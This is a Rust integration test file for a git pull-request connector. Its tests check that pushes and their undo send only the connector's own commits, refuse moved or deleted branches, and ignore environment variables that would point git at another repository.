    assert_eq!(local(&g, "ekip/fen-0001"), before, "the local branch was moved: {}", cards[1]);
    assert_eq!(local(&g, "ekip/Loud"), shouted, "the local branch was moved: {}", cards[2]);
    for card in &cards[1..] {
        assert_eq!(card["state"], "failed", "{card}");
        assert!(card["error"].as_str().is_some_and(|e| e.contains("already a branch in this repository")), "{card}");
    }
    assert_eq!(g.remote_branches(), "ekip/free\nmain\n");
    assert_eq!(local(&g, "ekip/free"), g.remote_log("ekip/free")[0]);
    // which follows the remote's, for a later `git pull` on it
    let follows = plain::command("git").args(["for-each-ref", "--format=%(upstream)", "refs/heads/ekip/free"]).current_dir(&g.b.dir).output().unwrap();
    assert_eq!(String::from_utf8_lossy(&follows.stdout).trim(), "refs/remotes/origin/ekip/free");
}

/// Nor does a push to a pull request the connector opened move the local branch, which may have
/// commits of its own by then.
#[test]
fn pr_push_leaves_unpushed_commits_on_the_local_branch() {
    let g = Gh::new("local-push", &["pr_open=approval", "pr_push=approval"]);
    let d = g.diff(GREETING, "ada");
    let open = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/greeting" }), &[&d]);
    assert_eq!(g.carry(&open)["state"], "done");
    let before = unpushed(&g, "ekip/greeting", false);
    let more = g.diff("diff --git a/hello.txt b/hello.txt\n--- a/hello.txt\n+++ b/hello.txt\n@@ -1,2 +1,3 @@\n hello world\n hello ekip\n+and more\n", "ada");
    let push = g.act("pr_push", &json!({ "diff": more, "branch": "ekip/greeting" }), &[&more]);
    assert_eq!(g.carry(&push)["state"], "done", "{}", g.card(&push));
    assert_eq!(g.remote_file("ekip/greeting", "hello.txt"), "hello world\nhello ekip\nand more\n");
    assert_eq!(local(&g, "ekip/greeting"), before, "the local branch was moved");
}

const MORE: &str = "diff --git a/hello.txt b/hello.txt\n--- a/hello.txt\n+++ b/hello.txt\n@@ -1,2 +1,3 @@\n hello world\n hello ekip\n+and more\n";

/// A push sends its own commit, on what the remote has, and nothing else of this repository: not
/// the commits of a local branch or tag that reads as the remote's branch, nor those the remote
/// had once and was made to forget. Undoing it is the same.
#[test]
fn pr_push_and_its_undo_send_no_other_commit_of_this_repository() {
    let g = Gh::new("only-its-own", &["pr_open=approval", "pr_push=approval"]);
    let d = g.diff(GREETING, "ada");
    let open = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/demo" }), &[&d]);
    assert_eq!(g.carry(&open)["state"], "done");
    let opened = g.remote_log("ekip/demo");
    let demo = opened[0].as_str();
    let commit = |file: &str| {
        git(&g.b.dir, &["checkout", "-q", "--detach", demo]);
        std::fs::write(g.b.dir.join(file), "not to be sent\n").unwrap();
        git(&g.b.dir, &["add", file]);
        git(&g.b.dir, &["-c", "user.name=fen", "-c", "user.email=fen@example.com", "commit", "-q", "-m", file]);
        let out = plain::command("git").args(["rev-parse", "HEAD"]).current_dir(&g.b.dir).output().unwrap();
        git(&g.b.dir, &["checkout", "-q", "main"]);
        String::from_utf8_lossy(&out.stdout).trim().to_string()
    };
    let private = commit("private.txt");
    for ambiguous in ["refs/heads/origin/ekip/demo", "refs/tags/origin/ekip/demo", "refs/tags/ekip/demo"] {
        git(&g.b.dir, &["update-ref", ambiguous, &private]);
    }
    // as this repository last saw the branch, before it was made shorter from elsewhere
    let withdrawn = commit("withdrawn.txt");
    git(&g.b.dir, &["update-ref", "refs/remotes/origin/ekip/demo", &withdrawn]);

    let more = g.diff(MORE, "ada");
    let push = g.act("pr_push", &json!({ "diff": more, "branch": "ekip/demo" }), &[&more]);
    let card = g.carry(&push);
    assert_eq!(card["state"], "done", "{card}");
    let pushed = g.remote_log("ekip/demo");
    assert_eq!(pushed[1..], opened[..], "the push sent more than its own commit");
    assert_eq!(g.remote_file("ekip/demo", "hello.txt"), "hello world\nhello ekip\nand more\n");

    g.b.ok(&["undo", &push, "--as", "ada"]);
    g.b.node_step();
    g.adapter();
    assert_eq!(g.card(&push)["state"], "reverted", "{}", g.card(&push));
    assert_eq!(g.remote_log("ekip/demo")[1..], pushed[..], "the undo sent more than its own commit");
    assert_eq!(g.remote_branches(), "ekip/demo\nmain\n");
}

/// A `git` that, on the connector's first push, runs `change` in the remote and then pushes: what
/// someone else does between the connector's look at the branch and its push.
fn git_that_first(g: &Gh, tag: &str, change: &str) -> PathBuf {
    let bin = g.b.base.join(format!("bin-{tag}"));
    std::fs::create_dir_all(&bin).unwrap();
    let real = String::from_utf8(plain::command("sh").args(["-c", "command -v git"]).output().unwrap().stdout).unwrap();
    let script = format!(
        "#!/bin/sh\ncase \" $* \" in *\" push \"*) if mkdir '{bin}/done' 2>/dev/null; then (cd '{remote}' && {change}) || exit 99; fi;; esac\nexec '{real}' \"$@\"\n",
        bin = bin.display(),
        remote = g.remote.display(),
        change = change.replace("git ", &format!("'{}' ", real.trim())),
        real = real.trim()
    );
    std::fs::write(bin.join("git"), script).unwrap();
    std::fs::set_permissions(bin.join("git"), std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    bin
}

/// A commit someone else made in the remote on `parent`, with a file of theirs. On no branch yet.
fn of_another(g: &Gh, parent: &str) -> String {
    let run = |args: &[&str]| {
        let out = plain::command("git").args(["-c", "user.name=bea", "-c", "user.email=bea@example.com"]).args(args).current_dir(&g.remote).output().unwrap();
        assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
        String::from_utf8_lossy(&out.stdout).trim().to_string()
    };
    run(&["commit-tree", &format!("{parent}^{{tree}}"), "-p", parent, "-m", "of another"])
}

/// A pull request opened and pushed to by the connector, and its two commits: the opening one and
/// the last. Then a diff that applies to the last.
fn pushed_twice(tag: &str) -> (Gh, String, Vec<String>, String) {
    let g = Gh::new(tag, &["pr_open=free", "pr_push=free"]);
    let d = g.diff(GREETING, "ada");
    let open = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/demo" }), &[&d]);
    assert_eq!(g.carry_free(&open, None)["state"], "done", "{}", g.card(&open));
    let more = g.diff(MORE, "ada");
    let push = g.act("pr_push", &json!({ "diff": more, "branch": "ekip/demo" }), &[&more]);
    assert_eq!(g.carry_free(&push, None)["state"], "done", "{}", g.card(&push));
    let log = g.remote_log("ekip/demo");
    let last = g.diff(LAST, "ada");
    (g, push, log, last)
}

const LAST: &str = "diff --git a/hello.txt b/hello.txt\n--- a/hello.txt\n+++ b/hello.txt\n@@ -1,3 +1,4 @@\n hello world\n hello ekip\n and more\n+and the last\n";

/// A push, and the undo of one, goes through only on the commit the connector last put there. A
/// collaborator's commit on top, a rewind and a replacement are each refused, and the words say
/// where the branch is and where the connector left it. Put back, the branch takes pushes again.
#[test]
fn a_push_and_an_undo_are_refused_when_the_branch_is_not_as_the_connector_left_it() {
    let (g, push, log, last) = pushed_twice("moved");
    let set = |to: &str| git(&g.remote, &["update-ref", "refs/heads/ekip/demo", to]);
    let try_push = || g.carry_free(&g.act("pr_push", &json!({ "diff": last, "branch": "ekip/demo" }), &[&last]), None);
    // (a collaborator's advance, a rewind, a replacement at the same height)
    let moves = [(of_another(&g, &log[0]), "did not put there"), (log[1].clone(), "taken back to an earlier"), (of_another(&g, &log[1]), "was replaced")];
    for (to, how) in &moves {
        set(to);
        let card = try_push();
        let said = card["error"].as_str().unwrap_or_default().to_string();
        assert!(card["state"] == "failed" && said.contains(how) && said.contains(to.as_str()) && said.contains(&log[0]) && said.contains("Nothing was sent"), "{how}: {card}");
        assert_eq!(&g.remote_log("ekip/demo")[0], to, "{how}: the push went through");
    }
    // as the connector left it again: a push, then the undo of it, both ordinary
    set(&log[0]);
    let card = try_push();
    assert_eq!(card["state"], "done", "{card}");
    let after = g.remote_log("ekip/demo");
    assert_eq!(after[1..], log[..]);
    g.undo(card["act"].as_str().unwrap(), None);
    assert_eq!(g.card(card["act"].as_str().unwrap())["state"], "reverted");
    assert_eq!(g.remote_log("ekip/demo")[1..], after[..]);
    // the undo of the earlier push, with a collaborator's commit on top
    let theirs = of_another(&g, &g.remote_log("ekip/demo")[0]);
    set(&theirs);
    g.undo(&push, None);
    let card = g.card(&push);
    assert!(card["state"] == "revert_failed" && card["error"].as_str().is_some_and(|e| e.contains("did not put there")), "{card}");
    assert_eq!(g.remote_log("ekip/demo")[0], theirs);
}

/// The same between the connector's look and its push: the remote takes the commit only on the
/// one that was looked at, so a rewind is not undone, a branch deleted is not made again, and
/// one replaced is not pushed over.
#[test]
fn a_branch_that_moves_just_before_the_push_is_left_as_it_was_put() {
    let (g, push, log, last) = pushed_twice("race");
    let other = of_another(&g, &log[1]);
    let ahead = of_another(&g, &log[0]);
    let at = || plain::command("git").args(["rev-parse", "--verify", "--quiet", "refs/heads/ekip/demo"]).current_dir(&g.remote).output().unwrap().stdout;
    let to = |id: &str| (format!("git update-ref refs/heads/ekip/demo {id}"), format!("{id}\n"));
    let moves = [("rewind", to(&log[1])), ("replace", to(&other)), ("advance", to(&ahead)), ("delete", ("git update-ref -d refs/heads/ekip/demo".to_string(), String::new()))];
    for (tag, (change, want)) in &moves {
        git(&g.remote, &["update-ref", "refs/heads/ekip/demo", &log[0]]);
        let act = g.act("pr_push", &json!({ "diff": last, "branch": "ekip/demo" }), &[&last]);
        let card = g.carry_free(&act, Some(&git_that_first(&g, tag, change)));
        assert!(card["state"] == "failed" && card["error"].as_str().is_some_and(|e| e.contains("git push failed")), "{tag}: {card}");
        assert_eq!(String::from_utf8_lossy(&at()), *want, "{tag}");
    }
    // the undo of a push, and the branch deleted under it
    git(&g.remote, &["update-ref", "refs/heads/ekip/demo", &log[0]]);
    g.undo(&push, Some(&git_that_first(&g, "undo", &moves[0].1 .0)));
    assert_eq!(g.card(&push)["state"], "revert_failed", "{}", g.card(&push));
    assert_eq!(String::from_utf8_lossy(&at()), moves[0].1 .1);
    // a `pr_open` whose branch someone made meanwhile, at a commit it could be pushed on top of
    let main = g.remote_log("main")[0].clone();
    let d = g.diff(GREETING, "ada");
    let open = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/new" }), &[&d]);
    let card = g.carry_free(&open, Some(&git_that_first(&g, "open", &format!("git update-ref refs/heads/ekip/new {main}"))));
    assert!(card["state"] == "failed" && card["error"].as_str().is_some_and(|e| e.contains("git push failed")), "{card}");
    assert_eq!(g.remote_log("ekip/new")[0], main);
    assert_eq!(local(&g, "ekip/new"), "");
}

/// With no record of the last commit it put there (a pull request an older connector opened, a
/// state file that was lost in part), the connector pushes nothing. One whose push landed, and
/// which stopped before it could say so, knows the commit for its own and does not push it twice.
#[test]
fn the_last_commit_the_connector_put_there_is_known_or_nothing_is_pushed() {
    let (g, _, log, last) = pushed_twice("unknown");
    let file = g.adapter_state().join("gh_pr_state.json");
    let kept: Value = serde_json::from_slice(&std::fs::read(&file).unwrap()).unwrap();
    assert_eq!(kept["tips"]["ekip/demo"], log[0]);
    let mut lost = kept.clone();
    lost.as_object_mut().unwrap().remove("tips");
    std::fs::write(&file, lost.to_string()).unwrap();
    let diff = g.b.base.join("last.diff");
    std::fs::write(&diff, LAST).unwrap();
    let act = "a".repeat(64);
    let req = json!({ "op": "apply", "act": act, "kind": "pr_push", "body": json!({ "diff": last, "branch": "ekip/demo" }).to_string(), "refs": [{ "id": last, "size": LAST.len(), "path": diff }] });
    let said = g.ask(&req, &[]);
    assert!(said["ok"] == false && said["error"].as_str().is_some_and(|e| e.contains("no record of the last commit")), "{said}");
    assert_eq!(g.remote_log("ekip/demo"), log);

    std::fs::write(&file, kept.to_string()).unwrap();
    assert_eq!(g.ask(&req, &[])["ok"], true);
    let after = g.remote_log("ekip/demo");
    assert_eq!(after[1..], log[..]);
    // as if it had stopped between the push and its last write
    let mut stopped = kept.clone();
    stopped["sending"] = json!({ "ekip/demo": { "what": format!("push {act}"), "commit": after[0] } });
    std::fs::write(&file, stopped.to_string()).unwrap();
    let said = g.ask(&req, &[]);
    assert_eq!(said["ok"], true, "{said}");
    assert_eq!(g.remote_log("ekip/demo"), after, "the push was made twice");
    let now: Value = serde_json::from_slice(&std::fs::read(&file).unwrap()).unwrap();
    assert_eq!((&now["tips"]["ekip/demo"], &now["pushes"][&act]["sha"]), (&json!(after[0]), &json!(after[0])));
}

/// A branch that is no longer on the remote is not made again by a push, from whatever this
/// repository still has of it.
#[test]
fn pr_push_to_a_branch_gone_from_the_remote_sends_nothing() {
    let g = Gh::new("gone", &["pr_open=approval", "pr_push=approval"]);
    let d = g.diff(GREETING, "ada");
    let open = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/demo" }), &[&d]);
    assert_eq!(g.carry(&open)["state"], "done");
    git(&g.remote, &["update-ref", "-d", "refs/heads/ekip/demo"]);
    let more = g.diff(MORE, "ada");
    let card = g.carry(&g.act("pr_push", &json!({ "diff": more, "branch": "ekip/demo" }), &[&more]));
    assert!(card["state"] == "failed" && card["error"].as_str().is_some_and(|e| e.contains("no longer on origin")), "{card}");
    assert_eq!(g.remote_branches(), "main\n");
}

/// A `pr_open` that fails leaves no branch behind, so the same name can be asked for again.
#[test]
fn pr_open_that_fails_leaves_no_local_branch() {
    let g = Gh::new("local-failed", &["pr_open=approval"]);
    let bad = g.diff("diff --git a/hello.txt b/hello.txt\n--- a/hello.txt\n+++ b/hello.txt\n@@ -1 +1,2 @@\n not what is there\n+hello ekip\n", "ada");
    let d = g.diff(GREETING, "ada");
    let open = |diff: &str| {
        let card = g.carry(&g.act("pr_open", &json!({ "diff": diff, "branch": "ekip/again" }), &[diff]));
        (card["state"].as_str().unwrap().to_string(), card["error"].to_string())
    };
    assert_eq!(open(&bad).0, "failed");
    assert_eq!(local(&g, "ekip/again"), "");
    // the remote takes no push
    let hook = g.remote.join("hooks").join("pre-receive");
    std::fs::write(&hook, "#!/bin/sh\nexit 1\n").unwrap();
    std::fs::set_permissions(&hook, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    let (state, error) = open(&d);
    assert!(state == "failed" && error.contains("git push failed"), "{state}: {error}");
    assert_eq!(local(&g, "ekip/again"), "");
    std::fs::remove_file(&hook).unwrap();
    assert_eq!(open(&d).0, "done");
}

/// The connector works on the repository it was told and no other: each of the variables that
/// point git elsewhere is set for it alone, to the person's checkout with a commit of their own
/// not pushed, or to another repository. The remote gets the diff on its own history, and the
/// person's branch, index and files stay as they were. So for a push and for its undo.
#[test]
fn the_connector_is_not_pointed_at_another_repository_by_its_environment() {
    for name in plain::OF_THE_CALLER {
        let (g, _, log, last) = pushed_twice(&format!("env-{}", name.to_lowercase()));
        // the person's checkout, on the branch of the pull request: a commit not pushed, a file
        // staged, and one neither
        let private = unpushed(&g, "ekip/demo", false);
        git(&g.b.dir, &["checkout", "-q", "ekip/demo"]);
        std::fs::write(g.b.dir.join("staged.txt"), "staged\n").unwrap();
        git(&g.b.dir, &["add", "staged.txt"]);
        std::fs::write(g.b.dir.join("loose.txt"), "loose\n").unwrap();
        let elsewhere = g.b.base.join("elsewhere");
        std::fs::create_dir_all(&elsewhere).unwrap();
        git(&elsewhere, &["init", "-q", "-b", "main"]);
        let checkout = || {
            let out = |args: &[&str]| String::from_utf8(plain::command("git").args(args).current_dir(&g.b.dir).output().unwrap().stdout).unwrap();
            (local(&g, "ekip/demo"), out(&["symbolic-ref", "HEAD"]), out(&["ls-files", "--stage"]), out(&["status", "--porcelain", "--untracked-files=all"]), out(&["diff", "HEAD"]))
        };
        let before = checkout();
        assert_eq!(before.0, private);
        let value = match name {
            "GIT_DIR" => g.b.dir.join(".git"),
            "GIT_WORK_TREE" => g.b.dir.clone(),
            "GIT_INDEX_FILE" => g.b.dir.join(".git").join("index"),
            "GIT_OBJECT_DIRECTORY" => elsewhere.join(".git").join("objects"),
            _ => elsewhere.join(".git"),
        };
        let env = [(name, value)];
        let diff = g.b.base.join("last.diff");
        std::fs::write(&diff, LAST).unwrap();
        let act = "a".repeat(64);
        let body = json!({ "diff": last, "branch": "ekip/demo" }).to_string();
        let said = g.ask(&json!({ "op": "apply", "act": act, "kind": "pr_push", "body": body, "refs": [{ "id": last, "size": LAST.len(), "path": diff }] }), &env);
        assert_eq!(said["ok"], true, "{name}: {said}");
        let pushed = g.remote_log("ekip/demo");
        assert_eq!(pushed[1..], log[..], "{name}: the push sent another history");
        let changed = |from: &str| String::from_utf8(plain::command("git").args(["diff", "--name-status", from, "refs/heads/ekip/demo"]).current_dir(&g.remote).output().unwrap().stdout).unwrap();
        assert_eq!(changed(&log[0]), "M\thello.txt\n", "{name}: the push sent other files");
        assert_eq!(g.remote_file("ekip/demo", "hello.txt"), "hello world\nhello ekip\nand more\nand the last\n", "{name}");
        assert!(checkout() == before, "{name}: the push changed the person's checkout: {:?}", checkout());

        let said = g.ask(&json!({ "op": "revert", "act": act, "kind": "pr_push", "outside": said["outside"] }), &env);
        assert_eq!(said["ok"], true, "{name}: {said}");
        assert_eq!(g.remote_log("ekip/demo")[1..], pushed[..], "{name}: the undo sent another history");
        assert_eq!(changed(&log[0]), "", "{name}: the undo sent other files");
        assert!(checkout() == before, "{name}: the undo changed the person's checkout: {:?}", checkout());
        assert_eq!(std::fs::read_dir(elsewhere.join(".git/objects")).unwrap().flatten().filter(|e| e.file_name().len() == 2).count(), 0, "{name}: commits were written elsewhere");
    }
}

/// Nor does the adapter hand any of them to a connector, whichever it runs.
#[test]
fn the_adapter_hands_no_connector_the_variables_that_point_git_elsewhere() {
    let b = Bench::new("adapter-env");
    b.ok(&["init", "--as", "ada"]);
    b.ok(&["outbox", "out", "--kind", "go=free", "--as", "ada"]);
    for name in plain::OF_THE_CALLER {
        let act = b.ok(&["emit", "--in", "out", "--tag", "do:go", "--body", name, "--as", "ada"]).trim().to_string();
        b.node_step();
        let seen = b.base.join(name);
        let script = format!("cat >/dev/null; env > '{}'; echo '{{\"ok\":true,\"outside\":\"x\"}}'", seen.display());
        let out = b.command(&["adapter", "out", "--once", "--", "sh", "-c", &script]).env(name, b.base.join("nowhere")).env("KEPT", "yes").output().unwrap();
        assert!(out.status.success(), "{act}: {}", String::from_utf8_lossy(&out.stderr));
        let env = std::fs::read_to_string(&seen).unwrap();
        assert!(env.contains("KEPT=yes") && !env.lines().any(|l| l.starts_with(&format!("{name}="))), "{name}: {env}");
    }
}

/// Started from a git hook or a rebase, neither the tests nor the connector they start do
/// anything to the repository they were started from.
#[test]
fn the_connector_in_a_test_leaves_the_repository_the_tests_were_started_from() {
    plain::from_a_hook("connector", "pr_push_and_its_undo_send_no_other_commit_of_this_repository");
}
